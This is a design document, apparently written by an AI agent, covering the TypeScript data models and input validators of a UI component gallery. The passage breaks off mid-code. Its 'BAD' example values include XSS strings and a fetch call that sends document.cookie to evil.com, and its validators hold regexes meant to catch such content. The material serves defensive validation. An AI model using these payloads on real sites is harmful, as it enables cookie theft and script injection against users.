# Data Models & Type System Complete Analysis

**Document Version**: 1.0.0  
**Analysis Date**: 2025-12-07  
**Analyzed By**: Team 2 - Data Models & Type System Analysis Agent  
**Project**: UI Component Gallery Demo  
**Related Documents**: 
- `module_architecture.md` (Section 1.7, Section 2)
- `CONTRACT_SPECIFICATION.md` (Data Models Section)
- `IMPLEMENTATION_SPECIFICATION.md` (Types Module)

---

## Table of Contents

1. [Type System Overview](#1-type-system-overview)
2. [Core Data Types Deep Analysis](#2-core-data-types-deep-analysis)
3. [Type Definition Code Examples](#3-type-definition-code-examples)
4. [Mock Data Structure Analysis](#4-mock-data-structure-analysis)
5. [Type Validation Rules Matrix](#5-type-validation-rules-matrix)
6. [Type Safety Strategies](#6-type-safety-strategies)
7. [Runtime Type Guards Design](#7-runtime-type-guards-design)
8. [TypeScript Advanced Patterns](#8-typescript-advanced-patterns)
9. [Data Transformation Pipeline](#9-data-transformation-pipeline)
10. [Type-Related Considerations](#10-type-related-considerations)

---

## 1. Type System Overview

### 1.1 Architecture Philosophy

The UI Component Gallery Demo employs a **type-first architecture** where TypeScript's static type system serves as the foundation for:

1. **Contract Enforcement**: Public API interfaces guarantee compile-time safety
2. **Runtime Validation**: Type guards complement static types for dynamic data
3. **Documentation**: Types serve as living documentation
4. **Refactoring Safety**: Strong typing enables confident code changes

### 1.2 Type System Hierarchy

```
                    ┌────────────────────────┐
                    │   ComponentDefinition  │ (Root Type)
                    │   - 10 fields          │
                    │   - 7 required         │
                    │   - 3 optional         │
                    └───────────┬────────────┘
                                │
                  ┌─────────────┴──────────────┐
                  │                            │
        ┌─────────▼────────┐        ┌─────────▼────────┐
        │   GalleryItem    │        │  ComponentCard   │
        │   (Display)      │        │  (Presentation)  │
        └──────────────────┘        └──────────────────┘

                    ┌────────────────────────┐
                    │     GalleryState       │ (App State)
                    │   - components[]       │
                    │   - filters            │
                    │   - selectedId         │
                    └───────────┬────────────┘
                                │
                    ┌───────────▼────────────┐
                    │     AppError           │ (Error Model)
                    │   - code (enum)        │
                    │   - severity (union)   │
                    │   - context            │
                    └────────────────────────┘

                    ┌────────────────────────┐
                    │      AppConfig         │ (Configuration)
                    │   - dataSource         │
                    │   - features           │
                    │   - security           │
                    └────────────────────────┘
```

### 1.3 Type Safety Levels

| Level | Description | Implementation |
|-------|-------------|----------------|
| **L1: Static** | TypeScript compile-time checks | Interface definitions, type annotations |
| **L2: Schema** | Zod/Yup runtime validation | Schema validators for API responses |
| **L3: Guard** | Type guard functions | `is ComponentDefinition` predicates |
| **L4: Assert** | Runtime assertions | Throw errors for invalid data |

---

## 2. Core Data Types Deep Analysis

### 2.1 ComponentDefinition - The Foundation Type

**Purpose**: Core data model representing a single UI component uploaded by designers.

**Type Definition**:
```typescript
interface ComponentDefinition {
  // === REQUIRED FIELDS (7) ===
  id: string;                    // Unique identifier (UUID v4)
  name: string;                  // Component display name
  description: string;           // Short description (max 200 chars)
  author: string;                // Creator name
  html: string;                  // Component HTML markup
  css: string;                   // Component styles (scoped)
  createdAt: string;             // ISO 8601 timestamp

  // === OPTIONAL FIELDS (3+) ===
  javascript?: string;           // Component behavior (JavaScript)
  thumbnail?: string;            // Base64 or URL to preview image
  tags?: string[];               // Categorization tags
  version?: string;              // Component version (semver format)
  category?: string;             // Primary category
  license?: string;              // License type (MIT, Apache, etc.)
  dependencies?: string[];       // Required external libraries
  metadata?: Record<string, any>;// Extensible metadata object
}
```

#### 2.1.1 Field-by-Field Analysis

##### **Field 1: `id` (string)**

**Purpose**: Uniquely identify each component across the system

**Type**: `string`

**Constraints**:
- MUST be unique across all components
- MUST match UUID v4 format: `xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx`
- MUST NOT be empty
- MUST NOT change once assigned

**Validation Rules**:
```typescript
const UUID_V4_REGEX = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i;

function validateId(id: string): boolean {
  return typeof id === 'string' && 
         id.length > 0 && 
         UUID_V4_REGEX.test(id);
}
```

**Default Value Strategy**:
```typescript
// Use crypto.randomUUID() (Node 15+, modern browsers)
id: crypto.randomUUID()

// Fallback for older environments
import { v4 as uuidv4 } from 'uuid';
id: uuidv4()
```

**Error Cases**:
- Empty string → `ERR_INVALID_COMPONENT_SCHEMA: missing id`
- Non-UUID format → `ERR_INVALID_COMPONENT_SCHEMA: invalid id format`
- Duplicate ID → `ERR_DUPLICATE_COMPONENT_ID`

---

##### **Field 2: `name` (string)**

**Purpose**: Human-readable component title displayed in gallery

**Type**: `string`

**Constraints**:
- MUST be 1-100 characters
- SHOULD be descriptive and unique
- MUST NOT contain HTML/script tags
- MUST be trimmed (no leading/trailing whitespace)

**Validation Rules**:
```typescript
function validateName(name: string): boolean {
  const trimmed = name.trim();
  return trimmed.length >= 1 && 
         trimmed.length <= 100 &&
         !/<script|<iframe|javascript:/i.test(trimmed);
}
```

**Default Value Strategy**: N/A (required field, no default)

**Error Cases**:
- Empty string → `ERR_INVALID_COMPONENT_SCHEMA: name required`
- Too long (>100 chars) → `ERR_INVALID_COMPONENT_SCHEMA: name too long`
- Contains HTML → `ERR_INVALID_COMPONENT_SCHEMA: name contains unsafe content`

**Example Values**:
```typescript
// GOOD
name: "Gradient Button"
name: "Responsive Card with Shadow"
name: "Animated Loading Spinner"

// BAD
name: ""                                    // Too short
name: "<script>alert('xss')</script>"       // Unsafe content
name: "A".repeat(101)                       // Too long
```

---

##### **Field 3: `description` (string)**

**Purpose**: Brief component description shown in gallery card

**Type**: `string`

**Constraints**:
- MUST be 1-200 characters
- SHOULD explain component purpose
- MUST NOT contain HTML/script tags
- MUST be trimmed

**Validation Rules**:
```typescript
function validateDescription(desc: string): boolean {
  const trimmed = desc.trim();
  return trimmed.length >= 1 && 
         trimmed.length <= 200 &&
         !/<script|<iframe|javascript:/i.test(trimmed);
}
```

**Default Value Strategy**: N/A (required field)

**Error Cases**:
- Empty string → `ERR_INVALID_COMPONENT_SCHEMA: description required`
- Too long (>200 chars) → `ERR_INVALID_COMPONENT_SCHEMA: description too long`

**Example Values**:
```typescript
// GOOD
description: "Modern button with gradient background and hover effect"
description: "Responsive card component with image, title, and CTA button"
description: "Loading spinner with smooth CSS animation"

// BAD
description: ""                             // Empty
description: "Desc".repeat(60)              // Too long (>200)
```

---

##### **Field 4: `author` (string)**

**Purpose**: Creator name/username for attribution

**Type**: `string`

**Constraints**:
- MUST be non-empty
- SHOULD be 1-50 characters
- MUST NOT contain HTML/script tags

**Validation Rules**:
```typescript
function validateAuthor(author: string): boolean {
  const trimmed = author.trim();
  return trimmed.length >= 1 && 
         trimmed.length <= 50 &&
         !/<script|<iframe|javascript:/i.test(trimmed);
}
```

**Default Value Strategy**: N/A (required field)

**Error Cases**:
- Empty string → `ERR_INVALID_COMPONENT_SCHEMA: author required`
- Too long (>50 chars) → `ERR_INVALID_COMPONENT_SCHEMA: author too long`

**Example Values**:
```typescript
// GOOD
author: "Alice Designer"
author: "John Doe (johndoe)"
author: "CodeCraftStudio"

// BAD
author: ""                                  // Empty
author: "<script>...</script>"              // Unsafe
```

---

##### **Field 5: `html` (string) - MOST COMPLEX VALIDATION**

**Purpose**: Component HTML markup to be rendered

**Type**: `string`

**Constraints**:
- MUST be non-empty
- MUST be valid HTML
- MUST be sanitized before rendering (via DOMPurify)
- SHOULD be < 100KB (maxComponentSize config)
- MUST NOT contain:
  - `<script>` tags (JavaScript goes in `javascript` field)
  - `<iframe>` tags
  - `on*` event handlers (onclick, onload, etc.)
  - `javascript:` protocol in href/src

**Validation Rules** (Most Complex):
```typescript
import DOMPurify from 'dompurify';

function validateHTML(html: string): {
  valid: boolean;
  sanitized?: string;
  errors: string[];
} {
  const errors: string[] = [];

  // 1. Length check
  if (html.trim().length === 0) {
    errors.push('HTML cannot be empty');
  }

  if (html.length > 100000) {
    errors.push('HTML exceeds 100KB size limit');
  }

  // 2. Parse check (valid HTML)
  try {
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');
    const parseErrors = doc.querySelectorAll('parsererror');
    if (parseErrors.length > 0) {
      errors.push('HTML parsing failed: malformed markup');
    }
  } catch (e) {
    errors.push(`HTML parsing error: ${e.message}`);
  }

  // 3. Dangerous content check
  if (/<script|<iframe/i.test(html)) {
    errors.push('HTML contains disallowed tags (<script>, <iframe>)');
  }

  if (/on\w+\s*=/i.test(html)) {
    errors.push('HTML contains inline event handlers (onclick, etc.)');
  }

  if (/javascript:/i.test(html)) {
    errors.push('HTML contains javascript: protocol');
  }

  // 4. Sanitize
  let sanitized: string | undefined;
  try {
    sanitized = DOMPurify.sanitize(html, {
      ALLOWED_TAGS: [
        'p', 'br', 'span', 'div', 'section', 'article',
        'h1', 'h2', 'h3', 'h4', 'h5', 'h6',
        'ul', 'ol', 'li', 'dl', 'dt', 'dd',
        'button', 'input', 'form', 'label', 'textarea',
        'img', 'svg', 'canvas',
        'table', 'thead', 'tbody', 'tr', 'td', 'th',
      ],
      ALLOWED_ATTR: ['class', 'id', 'style', 'title', 'alt', 'src', 'type', 'placeholder'],
      KEEP_CONTENT: true,
    });

    // Check if sanitization removed content
    if (sanitized !== html && sanitized.length < html.length * 0.5) {
      errors.push('Sanitization removed >50% of HTML (likely dangerous content)');
    }
  } catch (e) {
    errors.push(`Sanitization failed: ${e.message}`);
  }

  return {
    valid: errors.length === 0,
    sanitized,
    errors,
  };
}
```

**Default Value Strategy**: N/A (required field)

**Error Cases**:
- Empty string → `ERR_INVALID_COMPONENT_SCHEMA: html required`
- Malformed HTML → `ERR_INVALID_COMPONENT_SCHEMA: html parsing failed`
- Contains `<script>` → `ERR_SANITIZATION_FAILED: dangerous tags detected`
- Exceeds size limit → `ERR_INVALID_COMPONENT_SCHEMA: html too large`

**Example Values**:
```typescript
// GOOD
html: `<button class="btn-primary">
  <span>Click Me</span>
</button>`

html: `<div class="card">
  <img src="placeholder.jpg" alt="Card image" />
  <h3>Card Title</h3>
  <p>Card description goes here.</p>
  <button>Learn More</button>
</div>`

// BAD
html: ""                                              // Empty
html: "<button onclick='alert(1)'>Bad</button>"       // Inline handler
html: "<script>alert('xss')</script><div>Test</div>"  // Script tag
html: "<iframe src='evil.com'></iframe>"              // iframe tag
```

---

##### **Field 6: `css` (string)**

**Purpose**: Component styles to be applied

**Type**: `string`

**Constraints**:
- MUST be valid CSS (can be empty string)
- SHOULD be scoped to component classes
- MUST NOT import external resources (`@import url(...)`)
- SHOULD be < 50KB
- MUST NOT contain `javascript:` or `expression()` (IE-specific XSS)

**Validation Rules**:
```typescript
function validateCSS(css: string): {
  valid: boolean;
  errors: string[];
} {
  const errors: string[] = [];

  // 1. Size check
  if (css.length > 50000) {
    errors.push('CSS exceeds 50KB size limit');
  }

  // 2. Dangerous content check
  if (/javascript:|expression\(/i.test(css)) {
    errors.push('CSS contains disallowed javascript: or expression()');
  }

  // 3. External import check
  if (/@import\s+url\(/i.test(css)) {
    errors.push('CSS contains @import from external source');
  }

  // 4. Basic syntax check (very simple)
  const openBraces = (css.match(/{/g) || []).length;
  const closeBraces = (css.match(/}/g) || []).length;
  if (openBraces !== closeBraces) {
    errors.push('CSS has mismatched braces');
  }

  return {
    valid: errors.length === 0,
    errors,
  };
}
```

**Default Value Strategy**: Empty string `""` is allowed

**Error Cases**:
- Contains `javascript:` → `ERR_SANITIZATION_FAILED: dangerous CSS protocol`
- Exceeds size → `ERR_INVALID_COMPONENT_SCHEMA: css too large`
- Mismatched braces → `ERR_INVALID_COMPONENT_SCHEMA: css syntax error`

**Example Values**:
```typescript
// GOOD
css: `.btn-primary {
  background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
  border: none;
  padding: 12px 24px;
  color: white;
  border-radius: 4px;
  cursor: pointer;
}`

css: ""  // Empty is valid

// BAD
css: ".btn { background: url(javascript:alert(1)); }"  // javascript: protocol
css: "@import url('https://evil.com/xss.css');"        // External import
css: ".btn { color: red; "                             // Unclosed brace
```

---

##### **Field 7: `createdAt` (string)**

**Purpose**: Component creation timestamp

**Type**: `string` (ISO 8601 format)

**Constraints**:
- MUST be valid ISO 8601 timestamp
- MUST include timezone (preferably UTC)
- MUST be parseable by `new Date()`
- SHOULD NOT be in the future

**Validation Rules**:
```typescript
function validateCreatedAt(timestamp: string): {
  valid: boolean;
  date?: Date;
  errors: string[];
} {
  const errors: string[] = [];

  // 1. Parse date
  let date: Date | undefined;
  try {
    date = new Date(timestamp);
    if (isNaN(date.getTime())) {
      errors.push('Invalid ISO 8601 timestamp');
    }
  } catch (e) {
    errors.push(`Date parsing failed: ${e.message}`);
  }

  // 2. Future check
  if (date && date.getTime() > Date.now()) {
    errors.push('Timestamp is in the future');
  }

  // 3. ISO 8601 format check
  const iso8601Regex = /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(\.\d{3})?Z?$/;
  if (!iso8601Regex.test(timestamp)) {
    errors.push('Timestamp does not match ISO 8601 format');
  }

  return {
    valid: errors.length === 0,
    date,
    errors,
  };
}
```

**Default Value Strategy**:
```typescript
createdAt: new Date().toISOString()  // "2025-12-07T10:30:00.000Z"
```

**Error Cases**:
- Invalid format → `ERR_INVALID_COMPONENT_SCHEMA: invalid createdAt format`
- Future date → `ERR_INVALID_COMPONENT_SCHEMA: createdAt in future`
- Not parseable → `ERR_INVALID_COMPONENT_SCHEMA: createdAt parse error`

**Example Values**:
```typescript
// GOOD
createdAt: "2025-01-15T10:30:00Z"             // UTC
createdAt: "2025-01-15T10:30:00.123Z"         // With milliseconds
createdAt: "2025-01-15T10:30:00+09:00"        // With timezone

// BAD
createdAt: "2025-01-15"                       // Date only (no time)
createdAt: "15/01/2025 10:30"                 // Wrong format
createdAt: "invalid"                          // Not a date
createdAt: "2099-12-31T00:00:00Z"             // Future date
```

---

##### **Field 8: `javascript` (string | undefined) - OPTIONAL**

**Purpose**: Component behavior code (JavaScript)

**Type**: `string | undefined`

**Constraints**:
- CAN be undefined/omitted
- MUST be valid JavaScript if present
- MUST NOT exceed 50KB
- WILL be executed in sandboxed iframe (timeout: 5s)
- MUST NOT access parent window/localStorage
- SHOULD use standard DOM APIs only

**Validation Rules**:
```typescript
function validateJavaScript(js: string | undefined): {
  valid: boolean;
  errors: string[];
} {
  if (js === undefined) {
    return { valid: true, errors: [] };
  }

  const errors: string[] = [];

  // 1. Size check
  if (js.length > 50000) {
    errors.push('JavaScript exceeds 50KB size limit');
  }

  // 2. Dangerous globals check
  if (/window\.parent|window\.top|localStorage|sessionStorage/i.test(js)) {
    errors.push('JavaScript attempts to access parent window or storage');
  }

  // 3. eval() check
  if (/\beval\s*\(|Function\s*\(|setTimeout\s*\(.*string/i.test(js)) {
    errors.push('JavaScript uses eval() or dynamic code execution');
  }

  // 4. Syntax check (very basic)
  try {
    new Function(js); // Test if parseable
  } catch (e) {
    errors.push(`JavaScript syntax error: ${e.message}`);
  }

  return {
    valid: errors.length === 0,
    errors,
  };
}
```

**Default Value Strategy**: `undefined` (optional field)

**Error Cases**:
- Syntax error → `ERR_COMPONENT_RENDER_FAILED: script syntax error`
- Access parent → `ERR_COMPONENT_RENDER_FAILED: sandbox violation`
- Exceeds size → `ERR_INVALID_COMPONENT_SCHEMA: javascript too large`
- Timeout → `ERR_COMPONENT_RENDER_FAILED: script timeout`

**Example Values**:
```typescript
// GOOD
javascript: `
const btn = document.querySelector('.btn');
btn.addEventListener('click', () => {
  btn.classList.toggle('active');
});
`

javascript: undefined  // Omitted (static component)

// BAD
javascript: `window.parent.document.body.innerHTML = 'hacked';`  // Parent access
javascript: `eval('alert(1)');`                                  // eval()
javascript: `while(true) {}`                                     // Infinite loop
javascript: `fetch('https://evil.com/steal?data=' + document.cookie)`  // XSS
```

---

##### **Field 9: `thumbnail` (string | undefined) - OPTIONAL**

**Purpose**: Preview image URL or Base64 data

**Type**: `string | undefined`

**Constraints**:
- CAN be undefined/omitted
- MUST be either:
  - Valid HTTP/HTTPS URL
  - Base64 data URI (`data:image/...`)
- SHOULD be < 500KB
- MUST NOT be `javascript:` protocol

**Validation Rules**:
```typescript
function validateThumbnail(thumbnail: string | undefined): {
  valid: boolean;
  type?: 'url' | 'datauri';
  errors: string[];
} {
  if (thumbnail === undefined) {
    return { valid: true, errors: [] };
  }

  const errors: string[] = [];
  let type: 'url' | 'datauri' | undefined;

  // 1. Size check
  if (thumbnail.length > 500000) {
    errors.push('Thumbnail exceeds 500KB size limit');
  }

  // 2. Protocol check
  if (/javascript:/i.test(thumbnail)) {
    errors.push('Thumbnail contains javascript: protocol');
  }

  // 3. Type detection
  if (thumbnail.startsWith('data:image/')) {
    type = 'datauri';
    // Validate Base64
    const base64Regex = /^data:image\/(png|jpeg|jpg|gif|webp);base64,([A-Za-z0-9+/=]+)$/;
    if (!base64Regex.test(thumbnail)) {
      errors.push('Invalid Base64 data URI format');
    }
  } else if (/^https?:\/\//i.test(thumbnail)) {
    type = 'url';
    try {
      new URL(thumbnail); // Validate URL
    } catch (e) {
      errors.push(`Invalid URL: ${e.message}`);
    }
  } else {
    errors.push('Thumbnail must be HTTP(S) URL or data URI');
  }

  return {
    valid: errors.length === 0,
    type,
    errors,
  };
}
```

**Default Value Strategy**: `undefined` (optional field)

**Error Cases**:
- Invalid URL → `ERR_INVALID_COMPONENT_SCHEMA: invalid thumbnail URL`
- Invalid Base64 → `ERR_INVALID_COMPONENT_SCHEMA: invalid thumbnail data URI`
- Too large → `ERR_INVALID_COMPONENT_SCHEMA: thumbnail too large`

**Example Values**:
```typescript
// GOOD
thumbnail: "https://example.com/images/button-preview.png"
thumbnail: "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA..."
thumbnail: undefined  // Omitted

// BAD
thumbnail: "javascript:alert(1)"              // javascript: protocol
thumbnail: "ftp://example.com/image.png"      // Non-HTTP protocol
thumbnail: "data:image/png;base64,invalid@@"  // Invalid Base64
```

---

##### **Field 10: `tags` (string[] | undefined) - OPTIONAL**

**Purpose**: Categorization tags for filtering/search

**Type**: `string[] | undefined`

**Constraints**:
- CAN be undefined/omitted
- MUST be array of 0-10 strings
- EACH tag MUST be 1-50 characters
- Tags SHOULD be lowercase
- Tags MUST NOT contain special characters (alphanumeric + hyphen/underscore only)

**Validation Rules**:
```typescript
function validateTags(tags: string[] | undefined): {
  valid: boolean;
  normalized?: string[];
  errors: string[];
} {
  if (tags === undefined) {
    return { valid: true, errors: [] };
  }

  const errors: string[] = [];

  // 1. Array check
  if (!Array.isArray(tags)) {
    errors.push('Tags must be an array');
    return { valid: false, errors };
  }

  // 2. Length check
  if (tags.length > 10) {
    errors.push('Maximum 10 tags allowed');
  }

  // 3. Individual tag validation
  const normalized: string[] = [];
  tags.forEach((tag, idx) => {
    if (typeof tag !== 'string') {
      errors.push(`Tag at index ${idx} is not a string`);
      return;
    }

    const trimmed = tag.trim().toLowerCase();

    if (trimmed.length === 0) {
      errors.push(`Tag at index ${idx} is empty`);
      return;
    }

    if (trimmed.length > 50) {
      errors.push(`Tag at index ${idx} exceeds 50 characters`);
      return;
    }

    // Alphanumeric + hyphen/underscore only
    if (!/^[a-z0-9_-]+$/.test(trimmed)) {
      errors.push(`Tag at index ${idx} contains invalid characters`);
      return;
    }

    normalized.push(trimmed);
  });

  // 4. Duplicate check
  const uniqueTags = new Set(normalized);
  if (uniqueTags.size !== normalized.length) {
    errors.push('Duplicate tags found');
  }

  return {
    valid: errors.length === 0,
    normalized,
    errors,
  };
}
```

**Default Value Strategy**: `undefined` or `[]` (empty array)

**Error Cases**:
- Not an array → `ERR_INVALID_COMPONENT_SCHEMA: tags must be array`
- Too many tags → `ERR_INVALID_COMPONENT_SCHEMA: max 10 tags`
- Invalid characters → `ERR_INVALID_COMPONENT_SCHEMA: tag contains invalid chars`
- Duplicate tags → `ERR_INVALID_COMPONENT_SCHEMA: duplicate tags`

**Example Values**:
```typescript
// GOOD
tags: ["button", "gradient", "interactive"]
tags: ["form", "input", "validation", "responsive"]
tags: []          // Empty is valid
tags: undefined   // Omitted is valid

// BAD
tags: ["button", "gradient", "button"]       // Duplicate
tags: ["Button", "GRADIENT"]                 // Not lowercase
tags: ["tag with spaces"]                    // Spaces not allowed
tags: ["tag@special!"]                       // Special chars
tags: ["a".repeat(51)]                       // Tag too long
tags: Array(11).fill("tag")                  // Too many tags
```

---

### 2.2 GalleryState - Application State Model

**Purpose**: Global application state for gallery view

**Type Definition**:
```typescript
interface GalleryState {
  // === DATA ===
  components: ComponentDefinition[];        // All loaded components
  selectedComponentId: string | null;       // Currently selected component

  // === FILTERS & SEARCH ===
  filters: {
    tags: string[];                         // Active tag filters
    search: string;                         // Search query string
    category?: string;                      // Category filter
  };

  // === UI STATE ===
  modalOpen: boolean;                       // Detail modal visibility
  loading: boolean;                         // Data loading state
  error: AppError | null;                   // Error message (null if none)

  // === ACTIONS (Zustand) ===
  setComponents: (components: ComponentDefinition[]) => void;
  setSelectedComponent: (id: string | null) => void;
  setFilters: (filters: Partial<GalleryState['filters']>) => void;
  setModalOpen: (open: boolean) => void;
  setLoading: (loading: boolean) => void;
  setError: (error: AppError | null) => void;

  // === COMPUTED PROPERTIES ===
  getFilteredComponents: () => ComponentDefinition[];
  getSelectedComponent: () => ComponentDefinition | null;
}
```

#### 2.2.1 Field Analysis

**`components` (ComponentDefinition[])**:
- All loaded components from data source
- Initially empty `[]` before loading
- Populated by `loadComponents()` function
- Never contains duplicates (by `id`)

**`selectedComponentId` (string | null)**:
- ID of component selected for detail view
- `null` when no component is selected
- MUST match an `id` in `components` array when non-null

**`filters.tags` (string[])**:
- Array of active tag filters
- Empty `[]` means no tag filtering
- Uses AND logic: component must have ALL selected tags
- Each tag MUST exist in at least one component

**`filters.search` (string)**:
- Search query string
- Empty `""` means no search filtering
- Case-insensitive search across `name`, `description`, `author`
- Debounced by 300ms to prevent excessive filtering

**`filters.category` (string | undefined)**:
- Optional category filter
- Matches component's `category` field
- `undefined` means no category filtering

**`modalOpen` (boolean)**:
- `true` when detail modal is visible
- `false` when modal is closed
- Controls portal rendering of DetailModal

**`loading` (boolean)**:
- `true` while components are being loaded
- `false` after load completes (success or error)
- Used to show loading spinner

**`error` (AppError | null)**:
- Current error state
- `null` when no error
- Non-null when error occurred
- Auto-clears after 5 seconds (configurable)

#### 2.2.2 Computed Properties Logic

**`getFilteredComponents()` Implementation**:
```typescript
getFilteredComponents: () => {
  const state = get(); // Zustand get()
  let filtered = state.components;

  // 1. Apply search filter
  if (state.filters.search) {
    const query = state.filters.search.toLowerCase();
    filtered = filtered.filter(c =>
      c.name.toLowerCase().includes(query) ||
      c.description.toLowerCase().includes(query) ||
      c.author.toLowerCase().includes(query)
    );
  }

  // 2. Apply tag filter (AND logic)
  if (state.filters.tags.length > 0) {
    filtered = filtered.filter(c =>
      state.filters.tags.every(tag => c.tags?.includes(tag))
    );
  }

  // 3. Apply category filter
  if (state.filters.category) {
    filtered = filtered.filter(c =>
      c.category === state.filters.category
    );
  }

  return filtered;
}
```

**`getSelectedComponent()` Implementation**:
```typescript
getSelectedComponent: () => {
  const state = get();
  if (!state.selectedComponentId) return null;
  return state.components.find(c => c.id === state.selectedComponentId) || null;
}
```

---

### 2.3 GalleryItem - Display Subset Type

**Purpose**: Lightweight type for gallery card display (subset of ComponentDefinition)

**Type Definition**:
```typescript
interface GalleryItem {
  id: string;
  name: string;
  description: string;
  author: string;
  thumbnail?: string;
  tags?: string[];
  category?: string;
}
```

**Relationship to ComponentDefinition**:
```typescript
// GalleryItem is a Pick<> of ComponentDefinition
type GalleryItem = Pick<ComponentDefinition, 
  'id' | 'name' | 'description' | 'author' | 'thumbnail' | 'tags' | 'category'
>;
```

**Use Cases**:
1. **Gallery Card Rendering**: Only display fields needed for card
2. **Performance**: Avoid passing large `html`/`css`/`javascript` to every card
3. **API Optimization**: Fetch lightweight list first, full data on demand

**Transformation Function**:
```typescript
function toGalleryItem(component: ComponentDefinition): GalleryItem {
  return {
    id: component.id,
    name: component.name,
    description: component.description,
    author: component.author,
    thumbnail: component.thumbnail,
    tags: component.tags,
    category: component.category,
  };
}
```

---

### 2.4 AppConfig - Configuration Type

**Purpose**: Application configuration settings

**Type Definition**:
```typescript
interface AppConfig {
  // === DATA SOURCE ===
  dataSource: 'mock' | 'api' | 'localStorage';
  apiBaseUrl?: string;                      // Only if dataSource='api'

  // === RENDERING ===
  renderTimeout: number;                    // JavaScript execution timeout (ms)
  maxComponentSize: number;                 // Max HTML/CSS size (bytes)

  // === UI ===
  itemsPerPage: number;                     // Grid pagination (0 = no pagination)
  gridColumns: {
    mobile: number;
    tablet: number;
    desktop: number;
  };

  // === SECURITY ===
  enableSandbox: boolean;
  sanitizeHTML: boolean;
  allowedScriptAPIs: string[];              // e.g. ['DOM', 'Events']

  // === FEATURE FLAGS ===
  features: {
    codeHighlight: boolean;
    componentSearch: boolean;
    tagFilters: boolean;
    copyCode: boolean;
  };
}
```

**Default Configuration**:
```typescript
export const defaultConfig: AppConfig = {
  dataSource: 'mock',
  renderTimeout: 5000,
  maxComponentSize: 1000000,                // 1MB
  itemsPerPage: 0,                          // No pagination
  gridColumns: { 
    mobile: 1,                              // 1 column on mobile
    tablet: 2,                              // 2 columns on tablet
    desktop: 3                              // 3 columns on desktop
  },
  enableSandbox: true,
  sanitizeHTML: true,
  allowedScriptAPIs: ['DOM', 'Events'],
  features: {
    codeHighlight: true,
    componentSearch: true,
    tagFilters: true,
    copyCode: true,
  },
};
```

---

### 2.5 AppError - Error Model Type

**Purpose**: Structured error representation

**Type Definition**:
```typescript
type ErrorSeverity = 'info' | 'warning' | 'error' | 'critical';

type ErrorCode =
  | 'ERR_COMPONENT_LOAD_FAILED'
  | 'ERR_COMPONENT_RENDER_FAILED'
  | 'ERR_INVALID_COMPONENT_SCHEMA'
  | 'ERR_SANITIZATION_FAILED'
  | 'ERR_MODAL_LOAD_FAILED'
  | 'ERR_SEARCH_TIMEOUT';

interface AppError {
  code: ErrorCode;
  message: string;
  severity: ErrorSeverity;
  context?: {
    componentId?: string;
    details?: Record<string, any>;
  };
  timestamp: string;                        // ISO 8601
}
```

**Example Error Objects**:
```typescript
// Component load failed
const error1: AppError = {
  code: 'ERR_COMPONENT_LOAD_FAILED',
  message: 'Failed to load component: comp-001',
  severity: 'error',
  context: {
    componentId: 'comp-001',
    details: { reason: 'Network timeout' }
  },
  timestamp: '2025-12-07T10:30:00Z'
};

// Sanitization failed (critical)
const error2: AppError = {
  code: 'ERR_SANITIZATION_FAILED',
  message: 'Failed to sanitize component HTML. Content may be unsafe.',
  severity: 'critical',
  context: {
    componentId: 'comp-002',
    details: { reason: 'Script tag detected' }
  },
  timestamp: '2025-12-07T10:31:00Z'
};
```

---

## 3. Type Definition Code Examples

### 3.1 Complete Type Definitions File

**File**: `src/types/component.ts`

```typescript
/**
 * Component Type Definitions
 * 
 * Core data models for UI Component Gallery Demo
 */

// ============================================================================
// COMPONENT DEFINITION (Primary Type)
// ============================================================================

export interface ComponentDefinition {
  // === REQUIRED FIELDS ===
  
  /** Unique component identifier (UUID v4) */
  id: string;
  
  /** Component display name (1-100 chars) */
  name: string;
  
  /** Short description (1-200 chars) */
  description: string;
  
  /** Creator name/username */
  author: string;
  
  /** Component HTML markup (sanitized before render) */
  html: string;
  
  /** Component styles (scoped CSS) */
  css: string;
  
  /** Creation timestamp (ISO 8601) */
  createdAt: string;

  // === OPTIONAL FIELDS ===
  
  /** Component JavaScript (executed in sandbox) */
  javascript?: string;
  
  /** Preview image (URL or Base64 data URI) */
  thumbnail?: string;
  
  /** Categorization tags (max 10, 1-50 chars each) */
  tags?: string[];
  
  /** Semantic version (e.g., "1.0.0") */
  version?: string;
  
  /** Primary category */
  category?: ComponentCategory;
  
  /** License type (e.g., "MIT", "Apache-2.0") */
  license?: string;
  
  /** Required external libraries */
  dependencies?: string[];
  
  /** Extensible metadata object */
  metadata?: Record<string, any>;
}

// ============================================================================
// GALLERY ITEM (Display Subset)
// ============================================================================

export type GalleryItem = Pick<ComponentDefinition,
  | 'id'
  | 'name'
  | 'description'
  | 'author'
  | 'thumbnail'
  | 'tags'
  | 'category'
>;

// Alternative explicit definition:
// export interface GalleryItem {
//   id: string;
//   name: string;
//   description: string;
//   author: string;
//   thumbnail?: string;
//   tags?: string[];
//   category?: string;
// }

// ============================================================================
// COMPONENT CATEGORY (Enum Type)
// ============================================================================

export type ComponentCategory =
  | 'button'
  | 'form'
  | 'layout'
  | 'card'
  | 'navigation'
  | 'modal'
  | 'input'
  | 'animation'
  | 'other';

export const COMPONENT_CATEGORIES: readonly ComponentCategory[] = [
  'button',
  'form',
  'layout',
  'card',
  'navigation',
  'modal',
  'input',
  'animation',
  'other',
] as const;

// ============================================================================
// VALIDATION RESULT TYPES
// ============================================================================

export interface ValidationResult {
  valid: boolean;
  errors: string[];
}

export interface HTMLValidationResult extends ValidationResult {
  sanitized?: string;
}

export interface TagsValidationResult extends ValidationResult {
  normalized?: string[];
}

export interface ThumbnailValidationResult extends ValidationResult {
  type?: 'url' | 'datauri';
}

// ============================================================================
// TYPE GUARDS
// ============================================================================

/**
 * Type guard to check if data is a valid ComponentDefinition
 */
export function isComponentDefinition(data: unknown): data is ComponentDefinition {
  if (typeof data !== 'object' || data === null) {
    return false;
  }

  const obj = data as Record<string, unknown>;

  // Check required fields
  return (
    typeof obj.id === 'string' &&
    typeof obj.name === 'string' &&
    typeof obj.description === 'string' &&
    typeof obj.author === 'string' &&
    typeof obj.html === 'string' &&
    typeof obj.css === 'string' &&
    typeof obj.createdAt === 'string' &&
    // Optional fields (if present, must be correct type)
    (obj.javascript === undefined || typeof obj.javascript === 'string') &&
    (obj.thumbnail === undefined || typeof obj.thumbnail === 'string') &&
